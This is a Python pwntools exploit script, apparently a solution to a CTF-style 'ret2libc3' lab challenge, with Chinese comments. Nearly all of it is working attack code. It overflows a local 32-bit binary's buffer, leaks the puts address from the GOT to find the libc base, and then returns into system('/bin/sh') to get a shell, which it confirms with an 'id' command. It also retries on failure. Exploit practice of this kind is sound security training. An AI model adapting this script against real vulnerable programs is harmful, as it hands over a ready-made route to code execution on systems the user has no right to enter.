#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc3 等价题：两步 ret2libc（puts 泄露 libc 基址 -> system('/bin/sh')）"""
import os
import sys

from pwn import *

context.log_level = "info"
context.arch = "i386"
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, "..", "bin", "ret2libc3"))
# 本机 32 位 libc（不可用时回退到 /usr/lib/i386-linux-gnu/libc.so.6）
LIBC_CANDIDATES = [
    "/usr/lib/i386-linux-gnu/libc.so.6",
    "/lib/i386-linux-gnu/libc.so.6",
]
LIBC = next(p for p in LIBC_CANDIDATES if os.path.exists(p))
OFFSET = 0x6c  # 由 cyclic/gdb 实测


def leak_libc():
    io = process(BIN)
    elf = ELF(BIN, checksec=False)
    libc = ELF(LIBC, checksec=False)
    puts_plt = elf.plt["puts"]
    puts_got = elf.got["puts"]
    main = elf.symbols["main"]
    log.info("target = %s", BIN)
    log.info("puts@plt = %#x  puts@got = %#x  main = %#x", puts_plt, puts_got, main)
    log.info("offset = %#x (%d)", OFFSET, OFFSET)
    io.recvuntil(b"leak...\n")
    payload = b"A" * OFFSET + p32(puts_plt) + p32(main) + p32(puts_got)
    io.sendline(payload)
    leaked = io.recvn(4)
    puts_addr = u32(leaked)
    libc_base = puts_addr - libc.symbols["puts"]
    log.success("puts@libc = %#x, libc base = %#x", puts_addr, libc_base)
    assert libc_base & 0xFFF == 0, "libc 基址未页对齐，泄露可能失败"
    # 第二次溢出：返回 libc 中的 system("/bin/sh")
    system = libc_base + libc.symbols["system"]
    binsh = libc_base + next(libc.search(b"/bin/sh"))
    io.recvuntil(b"leak...\n")
    payload2 = b"B" * OFFSET + p32(system) + p32(main) + p32(binsh)
    io.sendline(payload2)
    sleep(0.3)
    io.sendline(b"id; echo PWNED_RET2LIBC3; pwd; exit")
    out = io.recvall(timeout=5)
    return io, out


def main():
    for attempt in range(1, 4):
        io = None
        try:
            io, out = leak_libc()
            text = out.decode("latin-1", "replace")
            sys.stdout.buffer.write(out)
            sys.stdout.flush()
            ok = "PWNED_RET2LIBC3" in text and "uid=" in text
            log.success("ret2libc3：泄露 libc 后调用 system('/bin/sh') 拿到 shell：%s", ok)
            io.close()
            if ok:
                return 0
        except Exception as e:
            log.warning("第 %d 次尝试失败：%s", attempt, e)
            if io:
                io.close()
    return 1


if __name__ == "__main__":
    sys.exit(main())
